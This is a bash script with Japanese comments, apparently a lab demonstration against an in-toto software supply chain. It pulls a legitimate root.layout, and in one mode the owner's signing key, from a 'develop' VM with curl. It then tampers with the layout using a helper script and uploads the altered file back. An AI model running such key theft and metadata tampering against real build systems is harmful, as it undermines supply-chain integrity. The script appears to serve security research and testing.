#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER_LAYOUT=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01

# develop VM で正規Layout fileの中身を確認
echo ">>    developでLayout fileの内容を確認します。"
# ssh vagrant@develop "
#     echo '>>    [通知] $(date) : VM02からスクリプト実行'; 
cd ..
python3 check_metadata.py --layout > script.log 2>&1
gnome-terminal -- bash -c "cat /home/vagrant/scudo/script.log"
cd attacker
read -p ">>    Enterキーを押すと次の処理に進みます。"

# 鍵流出の有無で処理を分ける
if [ $# -eq 0 ]; then
    # develop VMから正規のroot.layoutを取得
    echo ">>    develop VMからroot.layoutを取得"
    # scp vagrant@develop:${DEVELOP_LAYOUT}/root.layout ${ATTACKER_LAYOUT}/ecu01/
    curl http://develop:8000/download/layout_file/root.layout \
         -o ${ATTACKER_LAYOUT}/ecu01/root.layout

    echo ">>    取得したroot.layoutを改ざん(鍵なし)"    
    python3 ecu01/surreptitious_changes_layout.py

elif [ "$1" = "--key-compromise-layout" ]; then
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    # scp vagrant@develop:${DEVELOP_LAYOUT}/root.layout ${ATTACKER_LAYOUT}/ecu01/
    # scp vagrant@develop:${LAYOUT_KEY}/ecu01 ${ATTACKER_LAYOUT}/ecu01/key
    curl http://develop:8000/download/layout_file/root.layout \
         -o ${ATTACKER_LAYOUT}/ecu01/root.layout
    curl http://develop:8000/download/layout_file/ecu01 \
         -o ${ATTACKER_LAYOUT}/ecu01/key/ecu01

    echo ">>    取得したroot.layoutを改ざん(鍵あり)"
    python3 ecu01/surreptitious_changes_layout.py comp_key
else
    echo ">>    存在しない引数です：$1"
    exit 1
fi

# develop VM で改ざん済みLayout fileの中身を確認
echo ">>    developで改ざんしたLayout fileの内容を確認します。"
# ssh vagrant@develop "
    # echo '>>    [通知] $(date) : VM02からスクリプト実行';
cd ..
python3 check_metadata.py --layout > script.log 2>&1
gnome-terminal -- bash -c "cat /home/vagrant/scudo/script.log"
cd attacker
# "
read -p ">>    Enterキーを押すと次の処理に進みます。"

# develop VMに改ざん済みroot.layoutを格納
echo ">>    developに改ざんしたroot.layoutを格納"
# scp ${ATTACKER_LAYOUT}/root.layout vagrant@develop:${DEVELOP_LAYOUT}/
curl -F "file=@${ATTACKER_LAYOUT}/root.layout" \
     -F "path=suppliers_repo/layout_file/"  http://develop:8000/upload
